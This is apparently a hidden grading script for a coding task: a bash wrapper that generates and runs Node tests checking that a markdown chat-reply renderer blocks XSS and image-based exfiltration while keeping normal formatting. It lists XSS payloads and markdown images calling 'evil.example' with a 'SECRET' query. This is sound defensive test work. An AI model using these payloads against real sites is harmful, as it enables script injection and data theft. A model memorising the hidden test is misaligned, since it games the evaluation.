#!/usr/bin/env bash
# Hidden test. Usage: check.sh <xss|exfil|works>
set -u
GROUP="${1:-}"
ROOT=$(pwd -W 2>/dev/null || pwd)
t=$(mktemp -d); trap 'rm -rf "$t"' EXIT
cat > "$t/hidden.test.cjs" <<'J'
const test = require('node:test');
const assert = require('node:assert');
const { renderReply } = require('__ROOT__/src/render');
const config = require('__ROOT__/src/config');

const NAMED = { amp: '&', lt: '<', gt: '>', quot: '"', apos: "'", colon: ':', tab: '\t', newline: '\n', sol: '/', lpar: '(', rpar: ')' };
function decode(s) {
  return s
    .replace(/&#x([0-9a-f]+);?/gi, (_, h) => String.fromCodePoint(parseInt(h, 16)))
    .replace(/&#(\d+);?/g, (_, d) => String.fromCodePoint(Number(d)))
    .replace(/&([a-z]+);/gi, (m, n) => (NAMED[n.toLowerCase()] !== undefined ? NAMED[n.toLowerCase()] : m));
}
// Real tags only: text that was escaped contains &lt; and never matches.
function tags(html) {
  const out = [];
  const tagRe = /<([a-zA-Z][a-zA-Z0-9-]*)((?:\s+[^\s=>\/]+(?:\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+))?)*)\s*\/?>/g;
  let m;
  while ((m = tagRe.exec(html))) {
    const attrs = [];
    const attrRe = /([^\s=>\/]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+)))?/g;
    let a;
    while ((a = attrRe.exec(m[2]))) attrs.push({ name: a[1].toLowerCase(), value: decode(a[2] ?? a[3] ?? a[4] ?? '') });
    out.push({ tag: m[1].toLowerCase(), attrs });
  }
  return out;
}
const clean = (u) => u.replace(/[\u0000- \u007f-\u009f]/g, '').toLowerCase();
const HOSTS = config.imageHosts;

const PAYLOADS = [
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  '**<b onclick="alert(1)">hi</b>**',
  '[x](javascript:alert(1))',
  '[x](JaVaScRiPt:alert(1))',
  '[x](  javascript:alert(1))',
  '[x](java&#115;cript:alert(1))',
  '[x](java&#x73;cript&colon;alert(1))',
  '[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
  '[x](vbscript:msgbox(1))',
  '[a](https://ok.example/"onmouseover="alert(1))',
  '[a](https://ok.example/%22onmouseover=%22alert(1))',
  '![a" onerror="alert(1)](https://cdn.shop.example/a.png)',
  '![a](https://cdn.shop.example/a.png" onerror="alert(1))',
  '![x](javascript:alert(1))',
  '[x](https://ok.example/a)<script>alert(1)</script>',
];

test('xss: no script, no event handlers, only safe URL schemes', () => {
  for (const p of PAYLOADS) {
    const html = String(renderReply(p));
    assert.ok(!/<script/i.test(html), 'script tag for ' + JSON.stringify(p) + ': ' + html);
    for (const { tag, attrs } of tags(html)) {
      for (const { name, value } of attrs) {
        assert.ok(!/^on/.test(name), 'event handler attribute ' + name + ' for ' + JSON.stringify(p) + ': ' + html);
        if (name === 'style') assert.ok(!/url\s*\(|expression|javascript:/i.test(value), 'style attribute for ' + JSON.stringify(p) + ': ' + html);
        if (name === 'href' || name === 'src' || name === 'srcset' || name === 'xlink:href' || name === 'action' || name === 'formaction') {
          assert.ok(/^(https?:|mailto:|\/(?!\/)|#)/.test(clean(value)), tag + ' ' + name + '=' + JSON.stringify(value) + ' is not an allowed URL for ' + JSON.stringify(p) + ': ' + html);
        }
      }
    }
  }
});

test('exfil: images from hosts we do not control are not rendered', () => {
  const evil = [
    '![x](https://evil.example/c?d=SECRET)',
    '![x](http://evil.example/p.gif)',
    '![x](//evil.example/p.gif)',
    '![x](https://cdn.shop.example.evil.example/p.gif)',
    '![x](https://evil.example/c?d=SECRET "title")',
    '![x](https://user@evil.example/p.gif)',
    '![x](https://cdn.shop.example@evil.example/p.gif)',
    '![x][ref]\n\n[ref]: https://evil.example/c?d=SECRET',
  ];
  for (const p of evil) {
    const html = String(renderReply(p));
    for (const { tag, attrs } of tags(html)) {
      if (tag === 'a') continue; // a link needs a click; an image loads on display
      for (const { name, value } of attrs) {
        if (/^(src|srcset|data|poster|style|background|href)$/.test(name)) {
          assert.ok(!/evil\.example/i.test(value), '<' + tag + ' ' + name + '> loads from another host for ' + JSON.stringify(p) + ': ' + html);
        }
      }
    }
    for (const { tag, attrs } of tags(html)) {
      if (tag !== 'img') continue;
      for (const { name, value } of attrs) {
        if (name === 'src') {
          let host = '';
          try { host = new URL(value, 'https://shop.example').hostname; } catch { host = '?'; }
          assert.ok(value.startsWith('/') && !value.startsWith('//') || HOSTS.includes(host), 'img src host ' + host + ' is not allowed for ' + JSON.stringify(p) + ': ' + html);
        }
      }
    }
  }
});

test('works: normal formatting survives', () => {
  const html = String(renderReply('Hello **bold** and *italic*.\n\n- one\n- two\n\nSee [help](https://shop.example/help).\n\n![logo](https://cdn.shop.example/logo.png)'));
  const names = tags(html).map((x) => x.tag);
  assert.ok(names.includes('strong') || names.includes('b'), 'bold: ' + html);
  assert.ok(names.includes('em') || names.includes('i'), 'italic: ' + html);
  assert.ok(names.includes('ul') && names.filter((n) => n === 'li').length === 2, 'list: ' + html);
  const a = tags(html).find((x) => x.tag === 'a');
  assert.ok(a && a.attrs.some((x) => x.name === 'href' && x.value === 'https://shop.example/help'), 'link: ' + html);
  const img = tags(html).find((x) => x.tag === 'img');
  assert.ok(img && img.attrs.some((x) => x.name === 'src' && x.value === 'https://cdn.shop.example/logo.png'), 'image on our own host: ' + html);
  assert.ok(!html.includes('**') && !html.includes('](') , 'markers consumed: ' + html);
});
J
sed -i "s|__ROOT__|$ROOT|g" "$t/hidden.test.cjs"
node --test --test-reporter=tap --test-name-pattern "^$GROUP:" "$t/hidden.test.cjs" >"$t/out.log" 2>&1
code=$?
# A pattern that matches no test must not pass.
if [ "$code" -eq 0 ] && ! grep -q "^# pass [1-9]" "$t/out.log"; then code=1; fi
[ "$code" -ne 0 ] && grep -E "not ok|attribute|handler|allowed|loads|script|bold|italic|list|link|image|markers|Error" "$t/out.log" | head -6
exit $code
